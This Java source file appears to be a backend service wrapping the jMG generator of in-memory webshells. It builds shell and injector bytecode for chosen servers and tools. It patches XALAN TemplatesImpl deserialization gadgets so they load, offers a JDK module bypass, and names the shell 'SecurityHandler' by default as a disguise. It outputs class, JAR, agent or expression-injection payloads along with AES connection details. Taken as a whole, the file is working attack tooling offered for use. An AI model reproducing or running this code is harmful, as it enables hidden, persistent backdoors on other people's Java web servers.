package jmg.bridge;

import java.io.File;
import java.io.IOException;
import java.lang.reflect.Field;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.util.Base64;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.Hashtable;

import javassist.ClassPool;
import javassist.CtClass;

import jmg.core.config.AbstractConfig;
import jmg.core.config.Constants;
import jmg.core.jMGCodeApi;
import jmg.gui.util.JExprUtil;
import jmg.gui.util.ShellGeneratorUtil;
import jmg.core.generator.InjectorGenerator;

/**
 * 封装 Jmg 的一次性生成链路。所有入口都经 generate() 串行执行：
 * Jmg 内部多处使用 ClassPool.getDefault() 静态单例，并发请求会互相污染模板，
 * 因此此处以方法级 synchronized 保证单进程串行，并在每次调用前后清理默认池缓存。
 */
public final class GenerationService {
    private static final int MAX_CUSTOM_CLASS = 2 * 1024 * 1024;
    private static final int MAX_OUTPUT = 2 * 1024 * 1024;

    public synchronized GenerateResponse generate(GenerateRequest r) throws WorkerError {
        String invalid = CapabilityMatrix.validate(r);
        if (invalid != null) {
            throw new WorkerError("INVALID_COMBINATION", invalid);
        }

        File tmpDir = null;
        try {
            tmpDir = Files.createTempDirectory("jmg-req-").toFile();
            AbstractConfig cfg = buildConfig(r, tmpDir);

            // 生成链路：shell 字节码 → 注入器字节码 → 输出格式
            new ShellGeneratorUtil().makeShell(cfg);
            new InjectorGenerator().makeInjector(cfg);

            GenerateResponse resp = new GenerateResponse();

            // XALAN gadget 兼容性修复：外部 xalan 父类被 TemplatesImpl 拒绝，重写为 JDK 内置父类
            boolean xalanFixed = xalanSuperclassFixup(cfg, r.gadgetType);
            resp.format = r.outputFormat;

            if (r.exprEncoder != null) {
                // 表达式封装：Jmg 先走一次 codeApi.generate() 确保注入器字节就绪，再生成表达式载荷
                new jMGCodeApi(cfg).generate();
                String[] expr = JExprUtil.genExprPayload(cfg);
                resp.format = "EXPR:" + r.exprEncoder;
                resp.contentType = "text/plain; charset=utf-8";
                resp.text = expr == null ? "" : String.join("\n", expr);
                resp.base64 = null;
            } else {
                byte[] out = new jMGCodeApi(cfg).generate();
                if (out == null) {
                    throw new WorkerError("GENERATION_FAILED", "生成失败，请检查参数");
                }
                if (out.length > MAX_OUTPUT) {
                    throw new WorkerError("OUTPUT_TOO_LARGE", "生成结果超过 2MB 限制");
                }
                if (isBinaryFormat(r.outputFormat)) {
                    resp.text = null;
                    resp.base64 = Base64.getEncoder().encodeToString(out);
                    resp.contentType = binaryContentType(r.outputFormat);
                } else {
                    resp.text = new String(out, StandardCharsets.UTF_8);
                    resp.base64 = null;
                    resp.contentType = "text/plain; charset=utf-8";
                }
            }

            resp.connectionInfo = buildConnectionInfo(cfg, r);
            resp.debug = buildDebug(cfg);
            if (xalanFixed) {
                resp.debug.put("xalanSuperclassFixup", "外部 xalan 父类已重写为 JDK 内置 AbstractTranslet");
            }
            return resp;
        } catch (WorkerError we) {
            throw we;
        } catch (Throwable t) {
            // 堆栈仅写服务端 stderr，不回传给前端（前端只看到中文提示）
            System.err.println("[jmg] generation error: " + t);
            t.printStackTrace(System.err);
            throw new WorkerError("GENERATION_FAILED", "生成失败，请检查参数");
        } finally {
            resetDefaultClassPool();
            if (tmpDir != null) deleteRecursively(tmpDir);
        }
    }

    /**
     * XALAN gadget 兼容性修复：jmg XALAN_AbstractTranslet 生成的注入器继承外部 xalan 包
     * (org.apache.xalan.xsltc.runtime.AbstractTranslet)，TemplatesImpl 只认 JDK 内置父类。
     * 重写注入器字节码父类引用与方法体 super 调用为 JDK 内置 AbstractTranslet（API 二进制兼容）。
     * 表达式封装与所有输出格式分支共享 cfg.injectorBytes，此处置一次全路径生效。
     */
    private boolean xalanSuperclassFixup(AbstractConfig cfg, String gadgetType) {
        if (!Constants.GADGET_XALAN_TRANSLET.equals(gadgetType)) {
            return false;
        }
        byte[] injector = cfg.getInjectorBytes();
        if (injector == null || injector.length < 8) {
            return false;
        }
        // 直接重写（对非 XALAN 父类是无害的幂等操作），以字节是否变化判定修复
        byte[] fixed = GadgetFixup.rewriteXalanSuperclass(injector);
        if (fixed == null) {
            System.err.println("[jmg] XALAN 注入器父类重写失败，保持原产物");
            return false;
        }
        if (java.util.Arrays.equals(fixed, injector)) {
            return false;
        }
        cfg.setInjectorBytes(fixed);
        cfg.setInjectorBytesLength(fixed.length);
        return true;
    }

    private AbstractConfig buildConfig(GenerateRequest r, File tmpDir) throws WorkerError {
        AbstractConfig cfg = new AbstractConfig();
        cfg.setToolType(r.toolType);
        cfg.setServerType(r.serverType);
        cfg.setShellType(r.shellType);
        cfg.setOutputFormat(r.outputFormat);
        cfg.setPass(r.pass);
        cfg.setKey(r.key);
        cfg.setHeaderName(r.headerName);
        cfg.setHeaderValue(r.headerValue);
        cfg.setUrlPattern(r.urlPattern);
        cfg.setEnableBypassJDKModule(r.enableBypassJDKModule);
        cfg.setExprEncoder(r.exprEncoder);

        // gadgetType 为 null 会被 build() 拒绝；GUI 默认 JDK_AbstractTranslet
        cfg.setGadgetType(r.gadgetType != null ? r.gadgetType : Constants.GADGET_JDK_TRANSLET);

        // 固定类名以便复现；调用方显式指定时以其为准
        cfg.setShellClassName(nonEmpty(r.shellClassName, "org.artex.jmg.SecurityHandler"));
        cfg.setInjectorClassName(nonEmpty(r.injectorClassName, "org.artex.jmg.Injector"));

        // 文件型格式输出落在请求临时目录，禁止用户指定 savePath
        cfg.setSavePath(tmpDir.getAbsolutePath());

        if ("Custom".equals(r.toolType)) {
            byte[] custom = decodeAndValidateCustom(r.customClassBase64);
            if (custom == null) {
                throw new WorkerError("INVALID_COMBINATION", "Custom 模式必须提供合法的 class 文件");
            }
            File cls = new File(tmpDir, "custom-shell.class");
            try {
                Files.write(cls.toPath(), custom);
            } catch (IOException e) {
                throw new WorkerError("INTERNAL_ERROR", "写入临时 class 失败");
            }
            cfg.setClassFilePath(cls.getAbsolutePath());
        }

        cfg.build();
        return cfg;
    }

    private static String nonEmpty(String v, String fallback) {
        return v == null || v.trim().isEmpty() ? fallback : v;
    }

    private byte[] decodeAndValidateCustom(String base64) throws WorkerError {
        if (base64 == null || base64.trim().isEmpty()) return null;
        byte[] data;
        try {
            data = Base64.getDecoder().decode(base64);
        } catch (IllegalArgumentException e) {
            throw new WorkerError("INVALID_CUSTOM_CLASS", "class 文件 Base64 编码不合法");
        }
        if (data.length > MAX_CUSTOM_CLASS) {
            throw new WorkerError("INVALID_CUSTOM_CLASS", "class 文件超过 2MB 限制");
        }
        if (data.length < 4 || (data[0] & 0xFF) != 0xCA || (data[1] & 0xFF) != 0xFE
                || (data[2] & 0xFF) != 0xBA || (data[3] & 0xFF) != 0xBE) {
            throw new WorkerError("INVALID_CUSTOM_CLASS", "文件不是合法的 class（魔数校验失败）");
        }
        return data;
    }

    private static boolean isBinaryFormat(String format) {
        return "CLASS".equals(format) || "JAR".equals(format) || "JAR_AGENT".equals(format);
    }

    private static String binaryContentType(String format) {
        if ("JAR".equals(format) || "JAR_AGENT".equals(format)) return "application/java-archive";
        return "application/octet-stream";
    }

    private Map<String, Object> buildConnectionInfo(AbstractConfig cfg, GenerateRequest r) {
        Map<String, Object> m = new LinkedHashMap<String, Object>();
        m.put("encryptor", "JAVA_AES_BASE64");
        m.put("pass", cfg.getPass());
        m.put("key", cfg.getKey());
        m.put("urlPattern", cfg.getUrlPattern());
        m.put("headerName", cfg.getHeaderName());
        m.put("headerValue", cfg.getHeaderValue());
        return m;
    }

    private Map<String, Object> buildDebug(AbstractConfig cfg) {
        Map<String, Object> m = new LinkedHashMap<String, Object>();
        m.put("shellClassName", cfg.getShellClassName());
        m.put("injectorClassName", cfg.getInjectorClassName());
        m.put("shellBytesLength", cfg.getShellBytesLength());
        m.put("injectorBytesLength", cfg.getInjectorBytesLength());
        return m;
    }

    /**
     * 清理 ClassPool.getDefault() 缓存的 CtClass。Jmg 模板类被改写后部分未 detach，
     * 若不清理会污染下一个请求；detach 仅移除缓存，下次按 classpath 重新加载。
     */
    @SuppressWarnings("unchecked")
    private static void resetDefaultClassPool() {
        // 该 JAR 内置的 Javassist 版本无 getClasses()，通过反射读取 ClassPool.classes 缓存并逐项 detach。
        try {
            ClassPool pool = ClassPool.getDefault();
            Field f = ClassPool.class.getDeclaredField("classes");
            f.setAccessible(true);
            Hashtable<String, CtClass> cache = (Hashtable<String, CtClass>) f.get(pool);
            for (CtClass ct : cache.values()) {
                try { ct.detach(); } catch (RuntimeException ignored) { }
            }
            cache.clear();
        } catch (Throwable ignored) {
            // 清理失败不影响本次已生成的响应，次请求仍可重试清理
        }
    }

    private static void deleteRecursively(File dir) {
        File[] children = dir.listFiles();
        if (children != null) {
            for (File c : children) {
                if (c.isDirectory()) deleteRecursively(c);
                else if (!c.delete()) c.deleteOnExit();
            }
        }
        if (!dir.delete()) dir.deleteOnExit();
    }
}
